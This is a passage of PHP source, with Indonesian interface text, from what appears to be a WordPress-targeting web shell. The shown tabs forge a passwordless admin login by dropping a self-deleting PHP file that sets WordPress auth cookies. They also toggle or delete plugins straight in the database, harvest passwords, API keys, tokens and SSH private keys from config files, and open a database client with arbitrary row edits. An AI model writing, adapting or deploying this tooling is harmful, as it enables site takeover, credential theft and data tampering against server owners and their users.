                                <button type="button" class="btn btn-yellow" onclick="wpRowAction('deactivate', <?php echo h(json_encode($isfile)); ?>)">Nonaktifkan</button>
                            <?php else: ?>
                                <button type="button" class="btn btn-green" onclick="wpRowAction('activate', <?php echo h(json_encode($isfile)); ?>)">Aktifkan</button>
                            <?php endif; ?>
                            <button type="button" class="btn btn-red" onclick="wpRowAction('delete', <?php echo h(json_encode($isfile)); ?>)">Hapus</button>
                        </td>
                    </tr>
                <?php endforeach; if (!$wp_plugins): ?>
                    <tr><td colspan="5" class="muted">Tidak ada plugin terdeteksi di wp-content/plugins.</td></tr>
                <?php endif; ?>
                </tbody>
            </table>
        </form>
        <div class="muted" style="font-size:11px;margin-top:8px;">Aktivasi/nonaktivasi menulis langsung ke tabel options (active_plugins) &mdash; berlaku di request WordPress berikutnya; hook activation plugin tidak dijalankan.</div>
        <script>
        (function(){
            function wpBoxes(){ return document.querySelectorAll('#wpPlugForm input[name="paths[]"]'); }
            function wpPicks(){ return document.querySelectorAll('#wpPlugForm input[name="paths[]"]:checked'); }
            window.wpSelCountFn = function(){
                var n = wpPicks().length, el = document.getElementById('wpSelCount');
                if (el) el.textContent = n + ' dipilih';
                var all = document.getElementById('wpSelAll');
                if (all) all.checked = wpBoxes().length > 0 && n === wpBoxes().length;
                return n;
            };
            window.wpToggleAll = function(cb){ var b = wpBoxes(); for (var i = 0; i < b.length; i++) b[i].checked = cb.checked; wpSelCountFn(); };
            window.wpRowAction = function(op, file){
                if (!file) return;
                if (op === 'delete' && !confirm('Hapus plugin "' + file + '" permanen?')) return;
                document.getElementById('wpSingle').value = file;
                document.getElementById('wpBulkOp').value = op;
                document.getElementById('wpPlugForm').submit();
            };
            window.wpBulkAction = function(op){
                var n = wpSelCountFn();
                if (!n) { alert('Pilih minimal satu plugin dulu.'); return; }
                if (op === 'delete' && !confirm('Hapus ' + n + ' plugin terpilih secara PERMANEN?')) return;
                document.getElementById('wpSingle').value = '';
                document.getElementById('wpBulkOp').value = op;
                document.getElementById('wpPlugForm').submit();
            };
        })();
        </script>
    <?php endif; ?>
</div>
<?php endif; ?>
<?php if ($tab === 'wplogin'): ?>
<?php
$wp_users = array('ok' => false, 'users' => array(), 'admins' => array(), 'err' => '');
if ($wpsx_root !== '' && $wpsx_db['ok']) $wp_users = wpsx_wp_users($wpsx_db, $wpsx_prefix);
$wp_home = '';
if ($wpsx_root !== '' && $wpsx_db['ok']) {
    $wpg_home = wpsx_option_get($wpsx_db, $wpsx_prefix, 'home');
    if ($wpg_home['ok'] && $wpg_home['found']) $wp_home = (string)$wpg_home['value'];
}
$wp_base = '';
if ($wp_home !== '' && preg_match('#^https?://#i', $wp_home)) $wp_base = rtrim($wp_home, '/');
elseif ($wpsx_root !== '') $wp_base = rtrim(wpsx_path_url($wpsx_root), '/');
$wp_def_uid = 0;
if (!empty($wp_users['users'])) {
    foreach ($wp_users['users'] as $wu) { if (isset($wp_users['admins'][(int)$wu['ID']])) { $wp_def_uid = (int)$wu['ID']; break; } }
    if ($wp_def_uid === 0) $wp_def_uid = (int)$wp_users['users'][0]['ID'];
}
?>
<div class="box">
    <div class="name">WordPress Instant Login</div>
    <form method="get" style="margin:8px 0 12px 0; display:flex; gap:8px; flex-wrap:wrap; align-items:center;">
        <input type="hidden" name="tab" value="wplogin">
        <input type="hidden" name="path" value="<?php echo h($cwd_real); ?>">
        <span class="muted">WP root:</span>
        <input type="text" name="wproot" value="<?php echo h($wpsx_root !== '' ? $wpsx_root : (isset($_GET['wproot']) ? $_GET['wproot'] : '')); ?>" placeholder="auto-detect dari path sekarang" style="width:340px;font-size:11px;font-family:Consolas,monospace;">
        <input type="submit" class="btn" value="Scan">
    </form>
    <?php if ($wpsx_login_msg !== ''): ?>
        <div class="msg" style="color:<?php echo $wpsx_login_ok ? '#7ee787' : '#ff9da7'; ?>;margin-bottom:10px;"><?php echo h($wpsx_login_msg); ?></div>
    <?php endif; ?>
    <?php if ($wpsx_login_link !== ''): ?>
        <div class="box" style="margin-bottom:12px;background:#0f1a12;border-color:#2ea043;">
            <div class="muted" style="margin-bottom:6px;font-size:11px;">Link sekali pakai &mdash; buka di tab baru, cookie auth WP langsung terpasang, file login otomatis terhapus.</div>
            <div style="display:flex;gap:8px;flex-wrap:wrap;align-items:center;">
                <a class="btn btn-green" href="<?php echo h($wpsx_login_link); ?>" target="_blank" rel="noopener"><b>Buka Login &rarr; WP Admin</b></a>
                <button type="button" class="btn" onclick="widCopyText(this, <?php echo h(json_encode($wpsx_login_link)); ?>, 'tersalin')">Salin link</button>
            </div>
            <div class="muted" style="font-size:10px;margin-top:6px;word-break:break-all;"><?php echo h($wpsx_login_link); ?></div>
        </div>
    <?php endif; ?>
    <?php if ($wpsx_root === ''): ?>
        <div class="muted">WordPress tidak terdeteksi dari <code><?php echo h($cwd_real); ?></code>. Isi path WP root di atas.</div>
    <?php else: ?>
        <div class="muted" style="margin-bottom:10px;font-size:11px;">
            Root: <code><?php echo h($wpsx_root); ?></code>
            <?php if ($wp_base !== ''): ?> &middot; Site: <code><?php echo h($wp_base); ?></code>
                &middot; <a href="<?php echo h($wp_base); ?>/wp-login.php" target="_blank" rel="noopener">wp-login.php</a>
                &middot; <a href="<?php echo h($wp_base); ?>/wp-admin/" target="_blank" rel="noopener">wp-admin</a>
            <?php endif; ?>
            &middot; DB: <?php echo $wpsx_db['ok'] ? '<span style="color:#7ee787;">' . h($wpsx_db['kind']) . ' ok</span>' : '<span style="color:#ff7b72;">' . h($wpsx_db['err']) . '</span>'; ?>
        </div>
        <form method="post" style="margin-bottom:12px;padding:10px;background:#0f1117;border:1px solid #30363d;border-radius:6px;">
            <input type="hidden" name="action" value="wp_login_make">
            <input type="hidden" name="wproot" value="<?php echo h($wpsx_root); ?>">
            <div class="muted" style="margin-bottom:6px;">Pilih user WordPress, lalu buat link login instan (tanpa password):</div>
            <div style="display:flex;gap:8px;flex-wrap:wrap;align-items:center;">
                <?php if ($wp_users['ok'] && !empty($wp_users['users'])): ?>
                    <select name="wp_uid" style="min-width:260px;background:#0f1117;color:#e6edf3;border:1px solid #30363d;padding:7px 28px 7px 9px;border-radius:6px;font-size:11px;">
                        <?php foreach ($wp_users['users'] as $wu): $wid = (int)$wu['ID']; $is_ad = isset($wp_users['admins'][$wid]); ?>
                            <option value="<?php echo $wid; ?>"<?php echo $wid === $wp_def_uid ? ' selected' : ''; ?>>
                                #<?php echo $wid; ?> &mdash; <?php echo h($wu['user_login']); ?><?php echo !empty($wu['user_email']) ? ' (' . h($wu['user_email']) . ')' : ''; ?><?php echo $is_ad ? ' [administrator]' : ''; ?>
                            </option>
                        <?php endforeach; ?>
                    </select>
                    <input type="submit" class="btn btn-green" value="Buat Link Login Instan">
                <?php else: ?>
                    <span class="muted" style="font-size:11px;">Daftar user tidak kebaca dari DB: <?php echo h($wp_users['err'] !== '' ? $wp_users['err'] : 'tabel users kosong'); ?>. Masukkan user ID manual:</span>
                    <input type="number" name="wp_uid" min="1" value="1" style="width:90px;font-size:11px;">
                    <input type="submit" class="btn btn-green" value="Buat Link Login Instan">
                <?php endif; ?>
            </div>
            <div class="muted" style="font-size:10px;margin-top:6px;">Cara kerja: tulis file <code>wp_shell_login_*.php</code> sekali pakai di root WP, lalu buka link-nya. File langsung nge-bootstrap <code>wp-load.php</code>, set auth cookie untuk user terpilih, redirect ke wp-admin, dan menghapus dirinya sendiri.</div>
        </form>
        <form method="post" style="display:inline;">
            <input type="hidden" name="action" value="wp_login_clean">
            <input type="hidden" name="wproot" value="<?php echo h($wpsx_root); ?>">
            <input type="submit" class="btn btn-red" value="Bersihkan file login sementara" onclick="return confirm('Hapus semua wp_shell_login_*.php di root WP?');">
        </form>
    <?php endif; ?>
</div>
<?php endif; ?>
<?php if ($tab === 'util'): ?>
<?php
$util_ops = array(
    'b64enc' => 'Base64 Encode',
    'b64dec' => 'Base64 Decode',
    'hexenc' => 'Hex Encode',
    'hexdec' => 'Hex Decode',
    'urlenc' => 'URL Encode',
    'urldec' => 'URL Decode',
    'gzipenc' => 'Gzip Compress (output base64)',
    'gzipdec' => 'Gzip Decompress (input base64 / raw)',
);
$util_in = '';
$util_out = '';
$util_err = '';
$util_op = 'b64enc';
if (isset($_POST['util_submit'])) {
    $util_op = isset($_POST['util_op']) ? (string)$_POST['util_op'] : 'b64enc';
    if (!isset($util_ops[$util_op])) $util_op = 'b64enc';
    $util_in = isset($_POST['util_in']) ? (string)$_POST['util_in'] : '';
    if ($util_in === '') {
        $util_err = 'Input kosong.';
    } else {
        if ($util_op === 'b64enc') {
            $util_out = base64_encode($util_in);
        } elseif ($util_op === 'b64dec') {
            $clean = preg_replace('/\s+/', '', $util_in);
            $dec = base64_decode($clean, true);
            if ($dec === false) $util_err = 'Base64 tidak valid.';
            else $util_out = $dec;
        } elseif ($util_op === 'hexenc') {
            $util_out = bin2hex($util_in);
        } elseif ($util_op === 'hexdec') {
            $clean = preg_replace('/[^0-9a-fA-F]/', '', $util_in);
            if ($clean === '' || (strlen($clean) % 2) !== 0) {
                $util_err = 'Hex tidak valid (jumlah digit harus genap).';
            } else {
                $util_out = function_exists('hex2bin') ? hex2bin($clean) : pack('H*', $clean);
            }
        } elseif ($util_op === 'urlenc') {
            $util_out = rawurlencode($util_in);
        } elseif ($util_op === 'urldec') {
            $util_out = rawurldecode($util_in);
        } elseif ($util_op === 'gzipenc') {
            if (!function_exists('gzencode')) {
                $util_err = 'gzencode() tidak tersedia di PHP ini.';
            } else {
                $gz = gzencode($util_in, 9);
                if ($gz === false) $util_err = 'Gagal kompres.';
                else $util_out = base64_encode($gz);
            }
        } elseif ($util_op === 'gzipdec') {
            if (!function_exists('gzdecode') && !function_exists('gzinflate')) {
                $util_err = 'Fungsi gzip tidak tersedia di PHP ini.';
            } else {
                $raw = $util_in;
                if (substr($raw, 0, 2) !== "\x1f\x8b") {
                    $clean = preg_replace('/\s+/', '', $raw);
                    $raw = base64_decode($clean, true);
                    if ($raw === false) $raw = base64_decode($clean);
                }
                if ($raw === false || $raw === '') {
                    $util_err = 'Input bukan base64 / data gzip yang valid.';
                } else {
                    $dec = function_exists('gzdecode') ? @gzdecode($raw) : false;
                    if ($dec === false && function_exists('gzinflate') && strlen($raw) > 18) {
                        $dec = @gzinflate(substr($raw, 10, -8));
                    }
                    if ($dec === false) $util_err = 'Gagal decompress gzip.';
                    else $util_out = $dec;
                }
            }
        }
    }
}
?>
<div class="box">
    <div class="name">Encode / Decode</div>
    <div class="muted" style="margin-bottom:10px;">Base64, Hex, URL, Gzip — semua diproses di sisi PHP.</div>
    <form method="post">
        <div style="margin-bottom:10px;">
            <label class="muted" style="display:block;margin-bottom:4px;">Operasi</label>
            <select name="util_op" style="background:#0d1117;color:#e6edf3;border:1px solid #30363d;padding:7px 28px 7px 10px;border-radius:6px;min-width:260px;">
                <?php foreach ($util_ops as $uk => $ul): ?>
                    <option value="<?php echo h($uk); ?>"<?php echo $util_op === $uk ? ' selected' : ''; ?>><?php echo h($ul); ?></option>
                <?php endforeach; ?>
            </select>
        </div>
        <div style="margin-bottom:10px;">
            <label class="muted" style="display:block;margin-bottom:4px;">Input</label>
            <textarea name="util_in" rows="7" style="width:100%;box-sizing:border-box;background:#0d1117;color:#e6edf3;border:1px solid #30363d;padding:8px 10px;border-radius:6px;font-family:Consolas,monospace;font-size:12px;"><?php echo h($util_in); ?></textarea>
        </div>
        <div style="margin-bottom:12px;">
            <input type="submit" name="util_submit" value="Proses" class="btn btn-green">
        </div>
    </form>
    <?php if ($util_err !== ''): ?>
        <div style="background:#3a1f24;border:1px solid #69323b;color:#ff9da7;padding:8px 10px;border-radius:6px;margin-bottom:10px;"><?php echo h($util_err); ?></div>
    <?php endif; ?>
    <?php if ($util_out !== '' || (isset($_POST['util_submit']) && $util_err === '')): ?>
        <div style="margin-bottom:6px;display:flex;justify-content:space-between;align-items:center;gap:8px;">
            <label class="muted" style="margin:0;">Output <span style="font-size:10px;">(<?php echo strlen($util_out); ?> byte)</span></label>
            <button type="button" class="btn" onclick="var t=document.getElementById('utilOut'); if(t){t.focus();t.select();try{document.execCommand('copy');}catch(e){}; this.textContent='Copied'; var b=this; setTimeout(function(){b.textContent='Copy';},1200);}" style="padding:2px 8px;font-size:10px;">Copy</button>
        </div>
        <textarea id="utilOut" readonly rows="7" style="width:100%;box-sizing:border-box;background:#0d1117;color:#7ee787;border:1px solid #30363d;padding:8px 10px;border-radius:6px;font-family:Consolas,monospace;font-size:12px;"><?php echo h($util_out); ?></textarea>
    <?php endif; ?>
</div>
<?php endif; ?>
<?php if ($tab === 'cred'): ?>
<?php
$cred_root_in = isset($_POST['cred_root']) ? trim((string)$_POST['cred_root']) : (isset($_GET['cred_root']) ? trim((string)$_GET['cred_root']) : '');
if ($cred_root_in === '') $cred_root_in = $cwd_real;
$cred_root_real = @realpath($cred_root_in);
$cred_skip = !isset($_POST['cred_scan']) ? true : !empty($_POST['cred_skip']);
$cred_res = null;
if (isset($_POST['cred_scan'])) {
    if ($cred_root_real === false || !@is_dir($cred_root_real)) {
        $cred_res = array('rows' => array(), 'scanned' => 0, 'truncated' => false, 'elapsed' => 0, 'err' => 'Path tidak ditemukan: ' . $cred_root_in);
    } else {
        $cred_res = wpsx_cred_scan($cred_root_real, $cred_skip);
    }
}
$cred_types = array();
if ($cred_res !== null) {
    foreach ($cred_res['rows'] as $cr) {
        $ct = (string)$cr['type'];
        if (!isset($cred_types[$ct])) $cred_types[$ct] = 0;
        $cred_types[$ct]++;
    }
}
if ($cred_res !== null && $cred_res['err'] === '') $_SESSION['cred_rows'] = $cred_res['rows'];
$cred_rows_src = ($cred_res !== null) ? $cred_res['rows'] : (isset($_SESSION['cred_rows']) && is_array($_SESSION['cred_rows']) ? $_SESSION['cred_rows'] : array());
$cred_cands = cred_db_candidates($cred_rows_src);
$cred_test_msg = ''; $cred_test_ok = true;
if (isset($_POST['cred_dbtest'])) {
    $tcfg = array(
        'driver' => isset($_POST['cdb_driver']) ? (string)$_POST['cdb_driver'] : 'mysql',
        'host' => isset($_POST['cdb_host']) ? trim((string)$_POST['cdb_host']) : 'localhost',
        'port' => isset($_POST['cdb_port']) ? (int)$_POST['cdb_port'] : 0,
        'user' => isset($_POST['cdb_user']) ? (string)$_POST['cdb_user'] : '',
        'pass' => isset($_POST['cdb_pass']) ? (string)$_POST['cdb_pass'] : '',
        'dbname' => isset($_POST['cdb_db']) ? trim((string)$_POST['cdb_db']) : '',
        'path' => isset($_POST['cdb_path']) ? trim((string)$_POST['cdb_path']) : '',
    );
    if (!in_array($tcfg['driver'], array('mysql', 'pgsql', 'sqlite'), true)) {
        $cred_test_msg = 'Driver tidak didukung.'; $cred_test_ok = false;
    } else {
        $tc = dbcli_connect($tcfg);
        if ($tc['ok']) {
            $tl = dbcli_tables($tc);
            $cred_test_msg = 'Terhubung ke ' . $tcfg['driver'] . ' (' . ($tcfg['driver'] === 'sqlite' ? $tcfg['path'] : (($tcfg['user'] !== '' ? $tcfg['user'] . '@' : '') . $tcfg['host'] . ((int)$tcfg['port'] > 0 ? ':' . (int)$tcfg['port'] : '') . '/' . $tcfg['dbname'])) . ')' . ($tl['ok'] ? ' — ' . count($tl['list']) . ' tabel.' : '.');
            $cred_test_ok = true;
        } else { $cred_test_msg = 'Koneksi gagal: ' . $tc['err']; $cred_test_ok = false; }
    }
}
?>
<div class="box">
    <div class="name">Credential Hunter</div>
    <div class="muted" style="margin-bottom:10px;font-size:11px;">Scan file config (<code>wp-config.php</code>, <code>.env</code>, <code>config.php</code>, <code>settings.py</code>, <code>docker-compose.yml</code>, <code>.npmrc</code>, <code>id_rsa</code>, dll) untuk password, API key, token, DSN, private key. Baca saja, tidak ada yang dieksekusi.</div>
    <form method="post" style="margin-bottom:12px;display:flex;gap:8px;flex-wrap:wrap;align-items:center;padding:10px;background:#0f1117;border:1px solid #30363d;border-radius:6px;">
        <input type="hidden" name="path" value="<?php echo h($cwd_real); ?>">
        <span class="muted">Root scan:</span>
        <input type="text" name="cred_root" value="<?php echo h($cred_root_in); ?>" placeholder="path folder" style="width:360px;font-size:11px;font-family:Consolas,monospace;">
        <label class="muted" style="margin:0;display:flex;align-items:center;gap:4px;font-size:11px;"><input type="checkbox" name="cred_skip" value="1"<?php echo $cred_skip ? ' checked' : ''; ?>> Skip node_modules/vendor/uploads</label>
        <input type="submit" name="cred_scan" value="Scan Kredensial" class="btn btn-green">
    </form>
    <?php if ($cred_res !== null): ?>
        <?php if ($cred_res['err'] !== ''): ?>
            <div class="msg" style="color:#ff9da7;margin-bottom:10px;"><?php echo h($cred_res['err']); ?></div>
        <?php endif; ?>
        <div class="muted" style="margin-bottom:10px;font-size:11px;">
            Root: <code><?php echo h($cred_root_real !== false ? $cred_root_real : $cred_root_in); ?></code> &middot;
            file dicek: <b style="color:#7ee787;"><?php echo (int)$cred_res['scanned']; ?></b> &middot;
            temuan: <b style="color:#7ee787;"><?php echo count($cred_res['rows']); ?></b> &middot;
            waktu: <?php echo h((string)$cred_res['elapsed']); ?>s<?php if (!empty($cred_res['truncated'])): ?> &middot; <span style="color:#e3b341;">dipotong (batas 18s / 400 baris)</span><?php endif; ?>
        </div>
        <?php if (!empty($cred_types)): ?>
            <div style="display:flex;gap:6px;flex-wrap:wrap;margin-bottom:10px;">
                <?php foreach ($cred_types as $ctk => $ctv): ?><span class="btn" style="padding:2px 8px;font-size:10px;cursor:default;"><?php echo h($ctk); ?>: <b style="color:#7ee787;"><?php echo (int)$ctv; ?></b></span><?php endforeach; ?>
            </div>
        <?php endif; ?>
        <?php if (empty($cred_res['rows'])): ?>
            <div class="muted">Tidak ada kredensial yang cocok di file config yang ditemukan.</div>
        <?php else: ?>
            <div style="overflow:auto;">
            <table>
                <thead><tr><th>File</th><th>Type</th><th>Key</th><th>Value</th><th></th></tr></thead>
                <tbody>
                <?php foreach ($cred_res['rows'] as $cr): ?>
                    <tr>
                        <td style="word-break:break-all;"><code style="font-size:10px;color:#8e99ab;"><?php echo h($cr['file']); ?></code></td>
                        <td style="white-space:nowrap;"><span style="color:#e3b341;font-size:10px;"><?php echo h($cr['type']); ?></span></td>
                        <td style="word-break:break-word;"><?php echo h($cr['key']); ?></td>
                        <td style="word-break:break-all;font-family:Consolas,monospace;font-size:11px;color:#7ee787;"><?php echo h($cr['value']); ?></td>
                        <td class="quick" style="white-space:nowrap;">
                            <button type="button" class="btn" style="padding:1px 6px;font-size:10px;" onclick="widCopyText(this, <?php echo h(json_encode((string)$cr['value'])); ?>, 'copied')">copy</button>
                        </td>
                    </tr>
                <?php endforeach; ?>
                </tbody>
            </table>
            </div>
        <?php endif; ?>
    <?php endif; ?>
    <?php if ($cred_test_msg !== ''): ?>
        <div class="msg" style="color:<?php echo $cred_test_ok ? '#7ee787' : '#ff9da7'; ?>;margin:10px 0;"><?php echo h($cred_test_msg); ?></div>
    <?php endif; ?>
    <?php if (!empty($cred_cands)): ?>
        <div style="margin-top:14px;padding:10px;background:#0f1117;border:1px solid #30363d;border-radius:6px;">
            <div style="margin-bottom:6px;font-weight:bold;color:#e6edf3;font-size:11px;">Kandidat koneksi database (<?php echo count($cred_cands); ?>)</div>
            <div class="muted" style="margin-bottom:8px;font-size:10px;">Dari hasil scan (config / URL DSN). Edit kalau perlu, lalu <b>Test Connect</b> (cek inline) atau <b>Buka di DB Client</b> (config disimpan di session lalu redirect).</div>
            <?php foreach ($cred_cands as $ci => $cc): ?>
            <form method="post" style="padding:8px;border:1px solid #30363d;border-radius:6px;margin-bottom:8px;">
                <input type="hidden" name="path" value="<?php echo h($cwd_real); ?>">
                <input type="hidden" name="cred_root" value="<?php echo h($cred_root_in); ?>">
                <input type="hidden" name="cred_path" value="<?php echo h($cwd_real); ?>">
                <div class="muted" style="margin-bottom:6px;font-size:10px;">Sumber: <code><?php echo h($cc['src']); ?></code> (<?php echo h($cc['via']); ?>)</div>
                <div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(150px,1fr));gap:6px;">
                    <div>
                        <div class="muted" style="margin-bottom:2px;font-size:10px;">Driver</div>
                        <select name="cdb_driver" style="width:100%;font-size:11px;">
                            <?php foreach (array('mysql','pgsql','sqlite') as $dopt): ?><option value="<?php echo h($dopt); ?>"<?php echo $dopt === $cc['driver'] ? ' selected' : ''; ?>><?php echo h($dopt); ?></option><?php endforeach; ?>
                        </select>
                    </div>
                    <div>
                        <div class="muted" style="margin-bottom:2px;font-size:10px;">Host</div>
                        <input type="text" name="cdb_host" value="<?php echo h($cc['host']); ?>" style="width:100%;box-sizing:border-box;font-size:11px;font-family:Consolas,monospace;">
                    </div>
                    <div>
                        <div class="muted" style="margin-bottom:2px;font-size:10px;">Port</div>
                        <input type="text" name="cdb_port" value="<?php echo $cc['port'] > 0 ? (int)$cc['port'] : ''; ?>" placeholder="default" style="width:100%;box-sizing:border-box;font-size:11px;font-family:Consolas,monospace;">
                    </div>
                    <div>
                        <div class="muted" style="margin-bottom:2px;font-size:10px;">User</div>
                        <input type="text" name="cdb_user" value="<?php echo h($cc['user']); ?>" autocomplete="off" style="width:100%;box-sizing:border-box;font-size:11px;font-family:Consolas,monospace;">
                    </div>
                    <div>
                        <div class="muted" style="margin-bottom:2px;font-size:10px;">Password</div>
                        <input type="text" name="cdb_pass" value="<?php echo h($cc['pass']); ?>" autocomplete="off" style="width:100%;box-sizing:border-box;font-size:11px;font-family:Consolas,monospace;">
                    </div>
                    <div>
                        <div class="muted" style="margin-bottom:2px;font-size:10px;">Database</div>
                        <input type="text" name="cdb_db" value="<?php echo h($cc['dbname']); ?>" style="width:100%;box-sizing:border-box;font-size:11px;font-family:Consolas,monospace;">
                    </div>
                </div>
                <input type="hidden" name="cdb_path" value="">
                <div style="margin-top:8px;display:flex;gap:6px;align-items:center;flex-wrap:wrap;">
                    <button type="submit" name="cred_dbtest" value="1" class="btn btn-yellow">Test Connect</button>
                    <button type="submit" name="cred_dbopen" value="1" class="btn btn-green">Buka di DB Client</button>
                </div>
            </form>
            <?php endforeach; ?>
        </div>
    <?php endif; ?>
</div>
<?php endif; ?>
<?php if ($tab === 'dbcli'): ?>
<?php
$dbcli_msg = ''; $dbcli_ok = true;
$dbcli_avail = array();
if (class_exists('PDO')) { $pd = @PDO::getAvailableDrivers(); if (is_array($pd)) { if (in_array('mysql', $pd) || class_exists('mysqli')) $dbcli_avail[] = 'mysql'; if (in_array('pgsql', $pd)) $dbcli_avail[] = 'pgsql'; if (in_array('sqlite', $pd)) $dbcli_avail[] = 'sqlite'; } }
if (!$dbcli_avail) { $dbcli_avail = array('mysql'); }
$dbcli_act = isset($_POST['dbcli_act']) ? (string)$_POST['dbcli_act'] : '';
if ($dbcli_act === 'connect') {
    $cfg = array(
        'driver' => isset($_POST['dbcli_driver']) ? (string)$_POST['dbcli_driver'] : 'mysql',
        'host' => isset($_POST['dbcli_host']) ? trim((string)$_POST['dbcli_host']) : 'localhost',
        'port' => isset($_POST['dbcli_port']) ? (int)$_POST['dbcli_port'] : 0,
        'user' => isset($_POST['dbcli_user']) ? (string)$_POST['dbcli_user'] : '',
        'pass' => isset($_POST['dbcli_pass']) ? (string)$_POST['dbcli_pass'] : '',
        'dbname' => isset($_POST['dbcli_db']) ? trim((string)$_POST['dbcli_db']) : '',
        'path' => isset($_POST['dbcli_path']) ? trim((string)$_POST['dbcli_path']) : '',
    );
    if (!in_array($cfg['driver'], array('mysql', 'pgsql', 'sqlite'), true)) {
        $dbcli_msg = 'Driver tidak didukung.'; $dbcli_ok = false;
    } else {
        $tc = dbcli_connect($cfg);
        if ($tc['ok']) {
            $_SESSION['dbcli_cfg'] = $cfg;
            $dbcli_msg = 'Terhubung ke ' . $cfg['driver'] . ' (' . ($cfg['driver'] === 'sqlite' ? $cfg['path'] : $cfg['dbname']) . ').';
            $dbcli_ok = true;
        } else { $dbcli_msg = 'Koneksi gagal: ' . $tc['err']; $dbcli_ok = false; }
    }
} elseif ($dbcli_act === 'disconnect') {
    unset($_SESSION['dbcli_cfg']); $dbcli_msg = 'Koneksi ditutup.'; $dbcli_ok = true;
    $_POST = array();
}
$dbcli_cfg = (isset($_SESSION['dbcli_cfg']) && is_array($_SESSION['dbcli_cfg'])) ? $_SESSION['dbcli_cfg'] : null;
$dbcli_conn = $dbcli_cfg ? dbcli_connect($dbcli_cfg) : null;
$dbcli_tables = ($dbcli_conn && $dbcli_conn['ok']) ? dbcli_tables($dbcli_conn) : array('ok' => false, 'list' => array(), 'err' => '');
$dbcli_tbl = isset($_GET['dbtbl']) ? (string)$_GET['dbtbl'] : (isset($_POST['dbcli_tbl']) ? trim((string)$_POST['dbcli_tbl']) : '');
$dbcli_page = isset($_GET['dbpage']) ? max(1, (int)$_GET['dbpage']) : (isset($_POST['dbcli_page']) ? max(1, (int)$_POST['dbcli_page']) : 1);
$dbcli_tbl_ok = ($dbcli_conn && $dbcli_conn['ok'] && $dbcli_tbl !== '' && $dbcli_tables['ok'] && in_array($dbcli_tbl, $dbcli_tables['list'], true));
$dbcli_cols = $dbcli_tbl_ok ? dbcli_columns($dbcli_conn, $dbcli_tbl) : array('ok' => false, 'cols' => array(), 'pk' => array(), 'err' => '');
$dbcli_pk = ($dbcli_cols['ok'] && count($dbcli_cols['pk']) === 1) ? (string)$dbcli_cols['pk'][0] : '';
if ($dbcli_tbl_ok && $dbcli_cols['ok'] && ($dbcli_act === 'row_delete' || $dbcli_act === 'row_save' || $dbcli_act === 'row_insert')) {
    $d = $dbcli_conn['driver']; $qi = dbcli_qident($d, $dbcli_tbl);
    $fpost = isset($_POST['f']) && is_array($_POST['f']) ? $_POST['f'] : array();
    $npost = isset($_POST['nul']) && is_array($_POST['nul']) ? $_POST['nul'] : array();
    if ($dbcli_act === 'row_delete' || $dbcli_act === 'row_save') {
        $pkcol = isset($_POST['dbcli_pk_col']) ? (string)$_POST['dbcli_pk_col'] : '';
        $pkval = isset($_POST['dbcli_pk_val']) ? (string)$_POST['dbcli_pk_val'] : '';
        $valid_pk = false;
        foreach ($dbcli_cols['cols'] as $c) { if ($c['name'] === $pkcol && !empty($c['pk'])) { $valid_pk = true; break; } }
        if ($dbcli_pk === '' || !$valid_pk) {
            $dbcli_msg = 'Tabel ini tidak punya PK tunggal; edit/hapus baris nonaktif.'; $dbcli_ok = false;
        } elseif ($dbcli_act === 'row_delete') {
            $r = wpsx_db_exec($dbcli_conn, 'DELETE FROM ' . $qi . ' WHERE ' . dbcli_qident($d, $pkcol) . '=' . dbcli_quote($dbcli_conn, $pkval));
            if ($r[0]) { $dbcli_msg = 'Baris dihapus (' . $pkcol . '=' . $pkval . ') dari ' . $dbcli_tbl . '.'; $dbcli_ok = true; }
            else { $dbcli_msg = 'Gagal hapus baris: ' . $r[1]; $dbcli_ok = false; }
        } else {
            $sets = array();
            foreach ($dbcli_cols['cols'] as $c) {
                $cn = $c['name'];
                if ($cn === $pkcol || !array_key_exists($cn, $fpost)) continue;
                if (isset($npost[$cn])) $sets[] = dbcli_qident($d, $cn) . '=NULL';
                else $sets[] = dbcli_qident($d, $cn) . '=' . dbcli_quote($dbcli_conn, is_array($fpost[$cn]) ? '' : (string)$fpost[$cn]);
            }
            if (!$sets) { $dbcli_msg = 'Tidak ada kolom untuk disimpan.'; $dbcli_ok = false; }
            else {
                $r = wpsx_db_exec($dbcli_conn, 'UPDATE ' . $qi . ' SET ' . implode(', ', $sets) . ' WHERE ' . dbcli_qident($d, $pkcol) . '=' . dbcli_quote($dbcli_conn, $pkval));
                if ($r[0]) { $dbcli_msg = 'Baris diupdate (' . $pkcol . '=' . $pkval . ') di ' . $dbcli_tbl . '.'; $dbcli_ok = true; }
                else { $dbcli_msg = 'Gagal update baris: ' . $r[1]; $dbcli_ok = false; }
            }
        }
    } else {
        $cols = array(); $vals = array();
        foreach ($dbcli_cols['cols'] as $c) {
            $cn = $c['name'];
            if (!empty($c['auto']) || !array_key_exists($cn, $fpost)) continue;
            $cols[] = dbcli_qident($d, $cn);
            if (isset($npost[$cn])) $vals[] = 'NULL';
            else $vals[] = dbcli_quote($dbcli_conn, is_array($fpost[$cn]) ? '' : (string)$fpost[$cn]);
        }
        if (!$cols) { $dbcli_msg = 'Tidak ada kolom untuk diisi.'; $dbcli_ok = false; }
        else {
            $r = wpsx_db_exec($dbcli_conn, 'INSERT INTO ' . $qi . ' (' . implode(', ', $cols) . ') VALUES (' . implode(', ', $vals) . ')');
            if ($r[0]) {
                $last = '';
                if ($dbcli_conn['kind'] === 'mysqli') { $lid = (int)@$dbcli_conn['db']->insert_id; if ($lid > 0) $last = ' (insert_id ' . $lid . ')'; }
                elseif (isset($dbcli_conn['db']) && $dbcli_conn['db'] instanceof PDO) { try { $lid = (int)$dbcli_conn['db']->lastInsertId(); if ($lid > 0) $last = ' (insert_id ' . $lid . ')'; } catch (Exception $e) {} }
                $dbcli_msg = 'Baris baru ditambahkan ke ' . $dbcli_tbl . $last . '.'; $dbcli_ok = true;
            } else { $dbcli_msg = 'Gagal insert baris: ' . $r[1]; $dbcli_ok = false; }
        }
    }
}
$dbcli_rows = null; $dbcli_total = 0; $dbcli_berr = '';
if ($dbcli_tbl_ok) {
    $qi = dbcli_qident($dbcli_conn['driver'], $dbcli_tbl);
    $cr = wpsx_db_select($dbcli_conn, 'SELECT COUNT(*) AS c FROM ' . $qi);
    if ($cr['ok'] && !empty($cr['rows'])) { $cv = array_values($cr['rows'][0]); $dbcli_total = (int)$cv[0]; }
    $rr = wpsx_db_select($dbcli_conn, 'SELECT * FROM ' . $qi . ' LIMIT 100 OFFSET ' . (($dbcli_page - 1) * 100));
    if ($rr['ok']) $dbcli_rows = $rr['rows']; else $dbcli_berr = $rr['err'];
}
